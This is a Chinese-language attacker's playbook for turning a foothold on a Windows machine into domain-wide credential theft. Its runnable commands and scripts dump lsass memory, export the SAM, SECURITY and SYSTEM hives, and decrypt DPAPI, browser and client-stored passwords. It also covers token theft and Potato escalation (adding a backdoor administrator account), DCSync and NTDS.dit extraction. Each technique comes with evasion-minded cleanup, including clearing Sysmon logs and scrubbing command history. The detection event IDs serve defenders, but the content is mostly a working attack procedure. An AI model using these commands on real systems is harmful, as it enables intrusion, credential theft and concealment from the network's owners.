# CREDENTIAL-LATERAL-MANUAL — 凭据提取与横向移动作战卡

**本卡定位**：已经从一台主机拿到执行权（本地管理员 / 服务账户 / 域用户），目标是「把机器权限变成身份权限，再把身份权限铺满全网」。
覆盖 Windows 本地凭据 → 域内凭据 → 横向执行 → Linux 侧 → 离线破解 → 检测规避的完整闭环，每个手法给可直接跑的命令、前置权限、输出解读、事件 ID 与清理动作。
命令默认在攻击机（Kali/impacket 环境）执行，标注 `[目标]` 的在受害主机执行；占位符 `[DOM]`=域名、`[DC]`=域控 IP、`[TGT]`=目标 IP、`[NTLM]`=32 位 NTLM hash。

---

## 0. 工具基线与通用前置

```bash
# impacket 全家桶（绝大多数远程手法依赖）
python3 -m pip install --upgrade impacket
which secretsdump.py psexec.py wmiexec.py smbexec.py atexec.py dcomexec.py getST.py ticketer.py GetUserSPNs.py GetNPUsers.py Get-GPPPassword.py rbcd.py addcomputer.py printerbug.py
# certipy / lsassy / nxc / evil-winrm / chisel
pipx install certipy-ad
pipx install lsassy
pipx install netexec
gem install evil-winrm
curl -L https://github.com/jpillora/chisel/releases/latest/download/chisel_linux_amd64.gz | gunzip > chisel && chmod +x chisel
```

```bash
# 通用连通性 / 凭据有效性三连（先确认再谈横向）
nxc smb [TGT] -u user -p 'pass'            # SMB 签名、系统版本、是否 Pwn3d!
nxc winrm [TGT] -u user -p 'pass'          # WinRM 可达性
nxc ldap [DC] -u user -p 'pass' --users    # LDAP 读取权限
```

```powershell
# [目标] 拿到管理员后第一件事：确认自己是不是 SYSTEM / 有没有 SeDebug
whoami /priv
whoami /groups | findstr /i "High Mandatory"
```

---

## 一、Windows 本地凭据提取

### 1.1 `rundll32 comsvcs.dll MiniDump`（无文件落地）

```powershell
# [目标] 取 lsass PID
tasklist /fi "imagename eq lsass.exe"
powershell -c "Get-Process lsass | Select-Object Id,ProcessName"

# [目标] 导出完整内存（PID 用上一步的值，常见 600-900 区间）
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 672 C:\Windows\Temp\lsass.dmp full

# 变体：拷贝 dll 到可写目录再调用（绕某些白名单路径规则）
copy C:\Windows\System32\comsvcs.dll C:\Users\<USER>\comsvcs.dll
rundll32.exe C:\Users\<USER>\comsvcs.dll, MiniDump 672 C:\Users\<USER>\lsass.dmp full
```

**前置**：本地管理员 + `SeDebugPrivilege`（管理员组默认持有，UAC 提权后可用）；lsass 未开 RunAsPPL。
**读回**：dmp 文件 30–90 MB（x64）为正常；<5 MB 说明 dump 被截断或权限不足。落地后本地解：
```bash
pypykatz lsa minidump lsass.dmp
pypykatz lsa minidump lsass.dmp -o creds.json
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```
输出里 `Authentication Id : 0 ; 3e7 (00000000:000003e7)` 是机器账户；`* Username : svc_sql` + `* NTLM : aad3b435...:5fbc3d5fec8206a30f4b97c473f6d1f0` 是可直打的 hash；`* Password` 字段有明文说明该账户用了 WDigest/或开了 reversible encryption。
**检测**：Sysmon EID 1（`rundll32.exe` 命令行含 `comsvcs.dll, MiniDump`）、EID 11（`C:\Windows\Temp\*.dmp` 创建）；Windows 4688 同上；Defender 触发 `Behavior:Win32/DumpLsass`；EDR 关注 `comsvcs.dll` + `MiniDump` 字符串、以及 lsass 进程被 `PROCESS_VM_READ` 打开（内核回调）。
**清理**：
```powershell
Remove-Item C:\Windows\Temp\lsass.dmp -Force
Remove-Item C:\Users\<USER>\comsvcs.dll -Force
wevtutil cl "Microsoft-Windows-Sysmon/Operational"   # 仅在无集中采集时才有意义
```

### 1.2 `procdump -ma lsass.exe`

```powershell
# [目标] 官方签名工具，落地即用
procdump64.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp
procdump64.exe -accepteula -ma -n 1 -s 1 lsass.exe C:\Windows\Temp\lsass.dmp
procdump64.exe -accepteula -ma -w lsass.exe C:\Windows\Temp\   # 等待进程启动
```

**前置**：管理员 + SeDebug；9.x 之后 procdump 内建 lsass 拦截逻辑，Defender 对「procdump 写 lsass dump」有专门签名，实战需要改名 + 关闭实时防护或走排除目录。
**读回**：控制台 `Dump 1 complete: 120 MB written` 即成功；文件丢给 pypykatz 同上。
**检测**：4688/Sysmon 1 命令行 `-ma lsass.exe`；文件写入 `lsass.dmp`；procdump 自身 PE 签名 hash 黑名单（改名无效，Defender 用文件内容特征）。
**清理**：删 dmp + 删除 procdump64.exe（含 Zone.Identifier 备用流）。
```powershell
Remove-Item C:\Windows\Temp\lsass.dmp, C:\Windows\Temp\procdump64.exe -Force
Get-ChildItem C:\Windows\Temp\*.dmp | Remove-Item -Force
```

### 1.3 任务管理器转储（纯 GUI，零工具落地）

```powershell
# [目标] 图形操作：任务管理器 → 详细信息 → 选中 lsass.exe → 右键"创建转储文件"
# 输出路径固定：
C:\Users\<USER>\AppData\Local\Temp\lsass.DMP
# 命令行等价（打开 GUI 后用键盘操作）：taskmgr.exe
```

**前置**：管理员（UAC 提权后的任务管理器）；RunAsPPL 下任务管理器会直接失败并提示「拒绝访问」。
**读回**：`lsass.DMP`；同 pypykatz 解析。注意该路径在用户 profile 下，取证链上指向登录用户。
**检测**：Sysmon 11（文件创建 `lsass.DMP`）、4688 `taskmgr.exe` 拉起 + 内核 `PROCESS_VM_READ` 句柄；无命令行特征，靠文件落地与父进程关系。
**清理**：
```powershell
Remove-Item "$env:LOCALAPPDATA\Temp\lsass.DMP" -Force
```
`MiniDumpWriteDump` 系列（1.1/1.2/1.3）共同特征：dump 文件头 `MDMP` 魔数 + lsass 进程句柄；三者的差异只在「谁调用了 MiniDumpWriteDump」。

### 1.4 `nanodump`（PPL 绕过 / 直接系统调用 / 无文件）

```powershell
# [目标] 写文件 + fork（fork 后 dump 子进程，缩短 lsass 句柄持有时间）
nanodump.x64.exe --write C:\Windows\Temp\lsass.dmp --fork

# 直接系统调用，绕用户态 hook
nanodump.x64.exe -w C:\Windows\Temp\lsass.dmp --fork --syscall

# 无文件：把 dump 内容通过 --ssp 方式在内存中产出 mimikatz 兼容输出
nanodump.x64.exe --ssp

# 复制 lsass 全进程（PPL 场景下配合已解 PPL 使用）
nanodump.x64.exe --dup

# 加载自定义 DLL 到 lsass
nanodump.x64.exe --malicious-dll C:\Windows\Temp\evil.dll

# 静默退出，减少进程创建痕迹
nanodump.x64.exe -w C:\Windows\Temp\lsass.dmp --fork --silent-process-exit 0
```

**前置**：管理员；PPL（RunAsPPL=1/2）场景需要先解 PPL —— 漏洞驱动（RTCore64 / iqvw64e）、`PPLmedic`、或自带 PPL bypass 的模块；`--ssp` 需要能往 lsass 注入 DLL，同样依赖 PPL 状态。
**读回**：`--write` 产出标准 minidump；`--ssp` 直接打印
```
Username   Domain   NTLM
Administrator  DOM   5fbc3d5fec8206a30f4b97c473f6d1f0
```
**检测**：Sysmon 8/10（lsass 的 `CreateRemoteThread` / 跨进程内存访问）、Sysmon 1 中的 nanodump 进程名与 `--fork` 参数（改名后失效）；PPL 绕过会留驱动加载 7045 或易受攻击驱动句柄。
**清理**：
```powershell
Remove-Item C:\Windows\Temp\lsass.dmp -Force
# 若加载过驱动
sc.exe stop <driver>; sc.exe delete <driver>
```

### 1.5 `lsassy`（远程批量 dump，无需先落 tool）

```bash
# 密码认证，默认 comsvcs 方法
lsassy -d [DOM] -u user -p 'pass' [TGT]

# hash 认证
lsassy -d [DOM] -u user -H [NTLM] [TGT]

# 指定方法与落盘路径
lsassy -d [DOM] -u user -p 'pass' --method comsvcs --remote-path C:\Windows\Temp [TGT]
lsassy -d [DOM] -u user -p 'pass' --method nanodump --exec  [TGT]

# 批量 + 结果落盘 + 详细
lsassy -d [DOM] -u user -p 'pass' -o /tmp/loot -vv 10.10.10.0/24

# Kerberos 票据认证
lsassy -k -no-pass --dc-ip [DC] dom/user@[TGT]
```

**可选 `--method`**：`comsvcs`、`comsvcs_stealth`、`procdump`、`dllinject`、`rtlreportcrash`、`wer`、`dumpert`、`nanodump`、`mirror`。
**前置**：目标本地管理员（远程服务/远程线程需要）；SMB 445 可达、ADMIN$ 可写。
**读回**：
```
[+] [TGT] dom\svc_sql 5fbc3d5fec8206a30f4b97c473f6d1f0
[+] [TGT] dom\administrator 5fbc3d5fec8206a30f4b97c473f6d1f0
```
空结果对应三种情况：方法被 EDR 拦截（换 `nanodump`）、目标无交互式登录会话、或 lsass 受 PPL 保护。
**检测**：目标端服务创建 7045（`comsvcs_stealth` 除外）、`rundll32` 远程拉起、`C:\Windows\Temp\*.dmp`；批量扫描表现为同一源 IP 对多台主机 445 的连接 + 每次一段短暂的 SCM 会话。
**清理**：lsassy 自删临时服务与 dmp；手工核对：
```powershell
Get-Service | Where-Object {$_.Name -like "*lsassy*" -or $_.Name -like "*WinDisc*"}
Get-ChildItem C:\Windows\Temp\*.dmp -ErrorAction SilentlyContinue | Remove-Item -Force
```

### 1.6 SAM / SECURITY / SYSTEM 注册表 hive 导出 + 离线解密

```powershell
# [目标] 三个 hive 一个不能少（SYSTEM 提供 bootkey）
reg save HKLM\SAM      C:\Windows\Temp\sam.hive /y
reg save HKLM\SYSTEM   C:\Windows\Temp\system.hive /y
reg save HKLM\SECURITY C:\Windows\Temp\security.hive /y

# esentutl 副本方式（绕部分文件锁/审计）
esentutl.exe /y /vss C:\Windows\System32\config\SAM /d C:\Windows\Temp\sam.copy
```

```bash
# [攻击机] 离线解析本地账户 hash
secretsdump.py -sam sam.hive -system system.hive -security security.hive LOCAL

# 只要本地 hash（不给 -security）
secretsdump.py -sam sam.hive -system system.hive LOCAL

# 从 hive 里再抠 LSA secrets（服务账户明文、DPAPI_SYSTEM、机器账户）
secretsdump.py -security security.hive -system system.hive LOCAL
```

**前置**：本地管理员 / SYSTEM（`HKLM\SECURITY` 需要 SYSTEM 权限，管理员直接 `reg save` 会 Access Denied；先 `psexec -s` 或 `GodPotato` 到 SYSTEM）。
**读回**：
```
DOM\Administrator:500:aad3b435b51404eeaad3b435b51404ee:5fbc3d5fec8206a30f4b97c473f6d1f0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[DCC2] svc_backup:$DCC2$10240#svc_backup#a3f5...   ← 域缓存凭据（hashcat -m 2100）
[*] Cleaning up...
```
`aad3b435...` 开头 LM 恒为空 → 该账户 LM 已禁用；NTLM 为 `31d6cfe0d16ae931b73c59d7e0c089c0` 表示空密码。
**检测**：4688 `reg.exe save` + 目标为 `HKLM\SAM|SECURITY|SYSTEM`；Sysmon 11 在 `C:\Windows\Temp\*.hive`；`esentutl /vss` 触发 VSS 服务 7036；4663（开了 SACL 时对 `config\SAM` 的读）。
**清理**：
```powershell
Remove-Item C:\Windows\Temp\sam.hive,C:\Windows\Temp\system.hive,C:\Windows\Temp\security.hive,C:\Windows\Temp\sam.copy -Force
```

### 1.7 DPAPI：masterkey / backupkey / blob

```bash
# ① 域备份密钥（域管 / 或拿到 DC 的 DPAPI_SYSTEM 后）：一条命令解全森林用户主密钥
impacket-dpapi backupkeys -t domain -dc-ip [DC] -u 'dom\administrator' -p 'pass' --export
# 产出 backupkey.pvk

# ② 用户主密钥（需要该用户 SID + 密码或备份密钥）
impacket-dpapi masterkey -file 1a2b3c4d-1111-2222-3333-444455556666 -sid S-1-5-21-1111111111-2222222222-3333333333-1104 -password 'UserPass'
impacket-dpapi masterkey -file 1a2b3c4d-1111-2222-3333-444455556666 -sid S-1-5-21-...-1104 -pvk backupkey.pvk

# ③ 用 masterkey 解 blob（Chrome 的 encrypted_key、Credential Manager 的 *.vcrd、RDP 密码）
impacket-dpapi blob -file enc_key.blob -mk 3f8a...c2
```

```powershell
# [目标] 文件位置
# 主密钥：%APPDATA%\Microsoft\Protect\<SID>\<GUID>
# 凭据：  %APPDATA%\Microsoft\Credentials\<GUID>
# 系统级：%WINDIR%\System32\Microsoft\Protect\S-1-5-18\<GUID>
dir "$env:APPDATA\Microsoft\Protect" /s /b
dir "$env:APPDATA\Microsoft\Credentials" /s /b

# [目标] SharpDPAPI 一把梭（同用户上下文）
SharpDPAPI.exe masterkeys /password:UserPass
SharpDPAPI.exe masterkeys /pvk:backupkey.pvk
SharpDPAPI.exe credentials /unprotect
SharpDPAPI.exe vaults /unprotect
SharpDPAPI.exe rdg /unprotect
SharpDPAPI.exe certificates /machine
SharpDPAPI.exe machinemasterkeys /rpc
SharpDPAPI.exe blob /target:C:\Users\<USER>\AppData\Local\Google\Chrome\User Data\Local State
# mimikatz 等价
mimikatz # dpapi::masterkey /in:"%APPDATA%\Microsoft\Protect\<SID>\<GUID>" /password:UserPass
mimikatz # dpapi::cred /in:"%APPDATA%\Microsoft\Credentials\<GUID>"
```

**前置**：`masterkey -password` 只要该用户明文密码（离线即可，不需要在目标上执行）；`-pvk` 需要域备份密钥（域管或 DC 上的 `DPAPI_SYSTEM` LSA secret）；解机器级 masterkey 需要 SYSTEM。
**读回**：
```
[MASTERKEYFILE]
Guid             : 1a2b3c4d-... (key id)
Decrypted key    : 8f3c...e1  ← 32 字节，后面 -mk 用它
```
`dpapi::cred` 输出 `* Credential blob` 里的 `UserName` / `Credential` 字段就是目标明文密码。
**检测**：DPAPI 解密本身几乎不落日志；落地痕迹在「读 `%APPDATA%\Microsoft\Protect`」这一动作 —— Sysmon 11 无、4663（开 SACL）有；SharpDPAPI 进程名 + .NET 程序集加载（Sysmon 7 镜像加载）。
**清理**：DPAPI 不动文件，只删工具与产出：
```powershell
Remove-Item .\SharpDPAPI.exe, .\backupkey.pvk -Force
```

### 1.8 Chrome / Edge `Local State` + `Login Data` 解密

```powershell
# [目标] 拷三件套（Chrome）
copy "$env:LOCALAPPDATA\Google\Chrome\User Data\Local State" C:\Windows\Temp\ls.json
copy "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" C:\Windows\Temp\ld.db
copy "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Network\Cookies" C:\Windows\Temp\ck.db
# Edge
copy "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Local State" C:\Windows\Temp\ls.json
copy "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data" C:\Windows\Temp\ld.db
# 多 profile：Default / Profile 1 / Profile 2 …逐个取
```

```bash
# [攻击机] 1) 抽出 encrypted_key（去掉前 5 字节 "DPAPI"）
python3 - <<'PY'
import base64,json
ls=json.load(open('ls.json',encoding='utf-8'))
raw=base64.b64decode(ls['os_crypt']['encrypted_key'])
open('enc_key.blob','wb').write(raw[5:])
print('blob bytes:',len(raw)-5)
PY

# 2) 用 DPAPI masterkey 解出 32 字节 AES key
impacket-dpapi blob -file enc_key.blob -mk <masterkey-hex>
```

```python
# chrome_decrypt.py —— 3) 用 AES-GCM 解 Login Data 的 password_value
import sqlite3, shutil, sys
from Crypto.Cipher import AES

key = open('aes_key.bin','rb').read()          # 上一步 hex 转字节写盘
shutil.copy(sys.argv[1], 'LoginData.tmp')
con = sqlite3.connect('LoginData.tmp')
for origin, user, pw in con.execute(
        "select origin_url, username_value, password_value from logins"):
    if not pw:
        continue
    if pw[:3] in (b'v10', b'v11'):
        nonce, ct, tag = pw[3:15], pw[15:-16], pw[-16:]
        try:
            plain = AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)
        except Exception as e:
            plain = b'<%s>' % str(e).encode()
    else:
        plain = pw                                # 老版本裸 DPAPI blob，走 dpapi blob -mk
    print(f'{origin}\t{user}\t{plain.decode("utf-8","replace")}')
```

```powershell
# [目标] 一键版（同用户上下文，不用解 DPAPI）
SharpChromium.exe logins
SharpChromium.exe cookies
SharpChromium.exe history
# 或
Seatbelt.exe Chromium
```

**前置**：读该用户 profile 目录（同用户或管理员）；`v20` 前缀 = App-Bound Encryption（Chrome 127+），AES key 受 `IElevator` COM 保护，需要管理员 + 进程内解密，工具走 `chrome_inject` / `SharpChromium --v20`。
**读回**：`origin_url` 是登录页，`username_value`/明文密码成对出现；注意 `Login Data` 里的 `blacklisted_by_user=1` 表示用户在该站点选了「从不保存」。
**检测**：Sysmon 11 对 `Login Data` 的读取/复制、EDR 对浏览器 SQLite 文件的访问监控；`SharpChromium` 是知名 .NET 工具，AMSI 会打 `SharpChromium`/`SharpDPAPI` 类字符串。
**清理**：
```powershell
Remove-Item C:\Windows\Temp\ls.json,C:\Windows\Temp\ld.db,C:\Windows\Temp\ck.db -Force
```

### 1.9 凭据管理器：`cmdkey` / `vaultcmd` / `Get-StoredCredential`

```powershell
# [目标] 列出「保存的凭据」（域凭据、RDP、共享、第三方）
cmdkey /list
cmdkey /list:target=TERMSRV/10.10.10.20

# Windows Vault（Web Credentials / Windows Credentials）
vaultcmd /list
vaultcmd /listcreds:"Windows Credentials" /all
vaultcmd /listcreds:"Web Credentials" /all

# PowerShell 结构化读取（CredentialManager 模块）
Install-Module -Name CredentialManager -Force -Scope CurrentUser
Get-StoredCredential -AsCredentialObject
Get-StoredCredential -Target "TERMSRV/10.10.10.20" | % { $_.GetNetworkCredential() | select UserName,Password }

# 纯 .NET，不装模块
$v = New-Object Windows.Security.Credentials.PasswordVault
$v.RetrieveAll() | % { $_.RetrievePassword(); "{0} | {1} | {2}" -f $_.Resource,$_.UserName,$_.Password }
```

```powershell
# [目标] 解 vault 里的密文（同用户上下文）
SharpDPAPI.exe vaults /unprotect
SharpDPAPI.exe credentials /target:"%APPDATA%\Microsoft\Credentials" /unprotect
mimikatz # vault::cred
mimikatz # vault::list
```

**前置**：vault 内容按用户 DPAPI 加密 → 同用户上下文直接解；跨用户需该用户 masterkey（密码或备份密钥）。`cmdkey /list` 只显示 target 与 user，**不显示密码**，密码要经 vault/DPAPI 才拿得到。
**读回**：`Target: Domain:interactive=DOM\svc_sql` + `Type: Domain Password` → 该账户在目标上有保存的域凭据；`vaultcmd /listcreds` 输出 `Credential schema: ...` + `Resource: ...`；`.RetrievePassword()` 直接把明文打出来。
**检测**：4688 `cmdkey.exe`/`vaultcmd.exe`；PowerShell 4104 脚本块含 `PasswordVault`、`Get-StoredCredential`；`SharpDPAPI`/`vault::cred` 属高署名行为，Defender 与多数 EDR 有对应规则。
**清理**：不改动凭据本身；删除临时模块/工具。
```powershell
Remove-Item .\SharpDPAPI.exe -Force
```

### 1.10 浏览器 / 客户端凭据全清单

```powershell
# Firefox：profile 目录 + 两个数据库
dir "$env:APPDATA\Mozilla\Firefox\Profiles" /b
copy "$env:APPDATA\Mozilla\Firefox\Profiles\xxxxx.default-release\logins.json" C:\Windows\Temp\
copy "$env:APPDATA\Mozilla\Firefox\Profiles\xxxxx.default-release\key4.db"     C:\Windows\Temp\
copy "$env:APPDATA\Mozilla\Firefox\Profiles\xxxxx.default-release\cert9.db"     C:\Windows\Temp\

# FileZilla（密码 base64，不是加密）
type "$env:APPDATA\FileZilla\recentservers.xml"
type "$env:APPDATA\FileZilla\sitemanager.xml"

# WinSCP（注册表 + ini）
reg query "HKCU\Software\Martin Prikryl\WinSCP 2\Sessions" /s
type "$env:APPDATA\WinSCP.ini"

# Xshell / Xftp（会话文件里的 Password= 为 RSA 加密串）
dir "$env:APPDATA\NetSarang\Xshell\Sessions" /b
type "$env:APPDATA\NetSarang\Xshell\Sessions\*.xsh" | findstr /i "Host UserName Password"

# Navicat（注册表密文，Blowfish）
reg query "HKCU\Software\PremiumSoft\Navicat\Servers" /s
reg query "HKCU\Software\PremiumSoft\NavicatMongoDB\Servers" /s

# MobaXterm（ini 里的 [Passwords] 段）
type "$env:APPDATA\MobaXterm\MobaXterm.ini" | findstr /i "Passwords"
```

```bash
# FileZilla：base64 直接解
grep -oP '(?<=<Pass encoding="base64">).*?(?=</Pass>)' recentservers.xml | while read p; do echo "$p" | base64 -d; echo; done
# 老版本明文
grep -i "<Pass>" recentservers.xml
```

```bash
# WinSCP：给密文 + 主机名 + 用户名（主机名参与派生）
winscppasswd.exe <加密串> <hostname> <username>
# 批量：解 reg query 结果后逐条跑

# Firefox：直接吃 profile 目录
python3 firefox_decrypt.py /root/loot/xxxxx.default-release
python3 firefox_decrypt.py /root/loot/xxxxx.default-release -f json

# Navicat：Blowfish，版本 11 / 12 密钥不同
python3 -c "
from NavicatCrypto import NavicatCrypto
print(NavicatCrypto('12').DecryptString('0F2B4C...'))
"
# Xshell/Xftp：需在同用户上下文或提供 SID
SharpXDecrypt.exe
python3 XDecrypt.py -f session.xsh --sid S-1-5-21-...-1104

# MobaXterm：[Passwords] 段受 master password 保护
python3 mobaxterm_decrypt.py -f MobaXterm.ini -p 'MasterPass'
```

**前置**：读文件 = 同用户或管理员；WinSCP/Navicat/MobaXterm 的加密密钥派生依赖 **SID / 主机名 / 用户名 / master password**，缺一解不出 —— 所以拿不到明文时先补 SID（`whoami /user`）和主机名。
**读回**：FileZilla 解出即明文 FTP/SFTP 口令；WinSCP `Password=` 解出为登录口令；Navicat 解出 MySQL 口令（常是 root）；MobaXterm 的 `P<base64>` 是 SSH 口令或私钥口令。
**检测**：Sysmon 11（读 `logins.json`/`key4.db`/`recentservers.xml`）、4688 `reg query` 打 `PremiumSoft`/`Martin Prikryl`；`winscppasswd`/`SharpXDecrypt`/`NavicatCrypto` 是公开工具，EDR 有进程名与命令行双重特征。
**清理**：只删工具与临时副本；**不要**改客户端配置文件（会破坏业务并留下改动痕迹）。

### 1.11 内存字符串 / PowerShell 历史 / 剪贴板残留

```powershell
# [目标] PSReadLine 命令历史（最容易被忽略的明文金矿）
type "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
Select-String -Path "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" -Pattern "pass|pwd|secret|token|key|credential"
# 多用户 / 多主机
Get-ChildItem C:\Users\<USER>\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\*.txt -Recurse | Select-String -Pattern "password|net use|psexec|Invoke-"

# 剪贴板残留（同会话）
Get-Clipboard
Get-Clipboard -Format Text
powershell -c "[Windows.Forms.Clipboard]::GetText()"   # 需 Add-Type -AssemblyName System.Windows.Forms
```

```bash
# dump 文件里捞明文（-el = UTF-16LE，Windows 内部字符串多为宽字符）
strings -el lsass.dmp | grep -iE "password|passwd|pwd=|secret|connectionstring" | sort -u | head -50
strings -n 8 -el lsass.dmp | grep -E "^[A-Za-z0-9!@#\$%^&*_.-]{8,32}$" | sort -u
# 页面文件 / 休眠文件（需 SYSTEM，且文件被占用 → 用 raw 拷贝或 VSS）
strings -el pagefile.sys | grep -i "password"
strings -el hiberfil.sys | grep -i "password"
```

**前置**：读 `ConsoleHost_history.txt` 只需该用户权限；`pagefile.sys`/`hiberfil.sys` 需 SYSTEM + 绕过独占锁（VSS 快照或 `RawCopy`）。
**读回**：历史里 `net use \\fs01\share /user:dom\svc_sql Passw0rd!` 这类行就是可直接用的凭据；`strings -el` 命中 `Password=`、`PWD=`、连接串 `Server=...;Uid=...;Pwd=...` 即高价值。
**检测**：Sysmon 11（读 `ConsoleHost_history.txt`）、4688 `strings.exe`；`Get-Clipboard` 触发 PowerShell 4104 脚本块记录。
**清理**：
```powershell
# 只清自己追加的行，不要整文件删除（整删本身就是痕迹）
(Get-Content $hist) | Where-Object {$_ -notmatch 'Passw0rd'} | Set-Content $hist
```

### 1.12 令牌窃取：`incognito` / Potato 家族

```powershell
# [目标] 列出机器上所有可窃取令牌
incognito.exe list_tokens -u
# 以某令牌执行
incognito.exe execute -c "NT AUTHORITY\SYSTEM" cmd.exe
incognito.exe execute -c "DOM\svc_sql" powershell.exe -c "whoami; whoami /priv"
# meterpreter 内
meterpreter > use incognito
meterpreter > list_tokens -u
meterpreter > impersonate_token "NT AUTHORITY\SYSTEM"
```

```powershell
# [目标] Potato 家族：SeImpersonatePrivilege → SYSTEM
# 1) PrintSpoofer（Win10/Server2016-2019，最稳）
PrintSpoofer.exe -i -c cmd
PrintSpoofer.exe -c "cmd /c whoami && net user hacker P@ssw0rd! /add && net localgroup administrators hacker /add"

# 2) GodPotato（Server 2012-2022 通吃）
GodPotato.exe -cmd "cmd /c whoami"
GodPotato.exe -cmd "cmd /c whoami" -m 3

# 3) RoguePotato（需要外部 redirector + 端口 135）
RoguePotato.exe -r 10.10.10.50 -e "cmd /c whoami" -l 9999

# 4) JuicyPotato（老系统，需可用的 CLSID）
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c whoami" -t *
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c whoami" -t * -c "{4991d34b-80a1-4291-83b6-3328366b9097}"

# 5) SweetPotato（PrintSpoofer+Juicy 合集，编译后单文件）
SweetPotato.exe -p C:\Windows\System32\cmd.exe -a "/c whoami"
```

**前置**：`incognito list_tokens` 需要本地管理员；`execute -c` 对高完整性令牌仍需 SeDebug。Potato 家族需要 `SeImpersonatePrivilege` 或 `SeAssignPrimaryTokenPrivilege`（IIS AppPool、MSSQL、大多数服务账户默认有）。
**读回**：`incognito` 输出 `DelegationTokens` / `ImpersonationTokens` 两级列表，含 `DOM\administrator` 说明该域管在此机器有会话 → 直接 `execute -c` 即可拿到域管上下文；Potato 成功时直接回显 `nt authority\system`。
**检测**：4688 父进程异常（`spoolsv.exe` → `cmd.exe` 是 PrintSpoofer 典型链）；Sysmon 17/18（命名管道 `\\.\pipe\spoolss` 相关）；4690? 不适用 —— 主要靠 4688 父子关系 + `whoami /priv` 的 `SeImpersonate` 使用权（4673 敏感特权使用，需开审计）。
**清理**：
```powershell
# 删除自己创建的后门账户
net user hacker /delete
# 杀掉残留进程
Get-Process PrintSpoofer,GodPotato,JuicyPotato -ErrorAction SilentlyContinue | Stop-Process -Force
Remove-Item C:\Windows\Temp\PrintSpoofer.exe -Force
```

---

## 二、域内凭据

### 2.1 DCSync（DRSUAPI 复制）

```bash
# 全部域 hash（NTLM）
secretsdump.py -just-dc-ntlm [DOM]/user:'pass'@[DC]

# 全量（含 Kerberos 密钥、历史 hash）
secretsdump.py -just-dc [DOM]/user:'pass'@[DC]

# 只取 krbtgt / 只取某账户
secretsdump.py -just-dc-user krbtgt [DOM]/user:'pass'@[DC]
secretsdump.py -just-dc-user 'DOM\administrator' [DOM]/user:'pass'@[DC]

# hash 传递方式
secretsdump.py -hashes :[NTLM] [DOM]/user@[DC] -just-dc-ntlm

# Kerberos 票据
export KRB5CCNAME=/tmp/user.ccache
secretsdump.py -k -no-pass [DC] -just-dc-ntlm
```

```powershell
# [目标] mimikatz 等价（不落地 dmp，直接走 DRSUAPI）
mimikatz # lsadump::dcsync /domain:[DOM] /user:krbtgt /dc:[DC]
mimikatz # lsadump::dcsync /domain:[DOM] /all /csv
```

**前置**：账户需 `DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All`（域管、 Enterprise Admins、或 ACL 被授予）；`-just-dc-user` 只需对目标对象的复制权限。
**读回**：
```
[DC] Domain Users
DOM\krbtgt:502:aad3b435...:5fbc3d5fec8206a30f4b97c473f6d1f0:::
[*] Kerberos keys grabbed
krbtgt:aes256-cts-hmac-sha1-96:8f3c...
```
拿到 `krbtgt` NTLM/AES256 → 直接做黄金票据（见 3.9）；`Domain Users` RID 513 等 SID 用于伪造 PAC。
**检测**：**4662**（对象复制，属性 GUID `1131f6ad-9c07-11d1-f79f-00c04fc2dcd2` = Get-Changes、`1131f6aa-9c07-11d1-f79f-00c04fc2dcd2` = Get-Changes-All），Subject 为发起账户；4624 type 3（NTLM 网络登录）+ 来自非 DC 主机的 DRSUAPI 流量（TCP 135 → 动态 RPC，或 `drsuapi` 命名管道）；DC 上 `Directory Service Access` 审计必须开启才看得到 4662。
**清理**：不留持久化，但**必须**评估是否已复制 krbtgt（若已打，需双次 krbtgt 重置 + 全网票据失效）；攻击机侧 `rm -f *.ccache /tmp/*.tmp`。

### 2.2 NTDS.dit 离线提取

```powershell
# [目标] 方式一：ntdsutil IFM（生成可离线解析的完整快照）
ntdsutil "ac i ntds" "ifm" "create full C:\Windows\Temp\ntds" q q
# 产出：C:\Windows\Temp\ntds\Active Directory\ntds.dit
#       C:\Windows\Temp\ntds\registry\SYSTEM

# 方式二：VSS 快照（2008+ 用 diskshadow，vssadmin create shadow 仅 2003）
vssadmin list shadows
wmic shadowcopy call create Volume='C:\'
# 或 diskshadow 脚本
echo set context persistent nowriters > C:\Windows\Temp\ds.txt
echo add volume C: alias ntds >> C:\Windows\Temp\ds.txt
echo create >> C:\Windows\Temp\ds.txt
echo expose %ntds% C:\Windows\Temp\shadow >> C:\Windows\Temp\ds.txt
diskshadow /s C:\Windows\Temp\ds.txt
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\ntds.dit C:\Windows\Temp\ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\System32\config\SYSTEM C:\Windows\Temp\SYSTEM

# 方式三：esentutl 直拷（部分环境可用）
esentutl.exe /y /vss C:\Windows\NTDS\ntds.dit /d C:\Windows\Temp\ntds.dit
```

```bash
# [攻击机] 离线解析
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL
secretsdump.py -ntds ntds.dit -system SYSTEM -security SECURITY LOCAL
# hashcat 直吃 secretsdump 输出
hashcat -m 1000 ntds_hashes.txt rockyou.txt
```

**前置**：域控本地管理员或 SYSTEM；`ntdsutil ifm` 需要 `SeBackupPrivilege`（Backup Operators 组即可）。
**读回**：`secretsdump` 输出每域用户 `domain\user:rid:lm:ntlm:::`；`[*] Kerberos keys grabbed` 段给 AES128/AES256（做银票/黄金票用）；`$MACHINE.ACC` 是机器账户密钥。
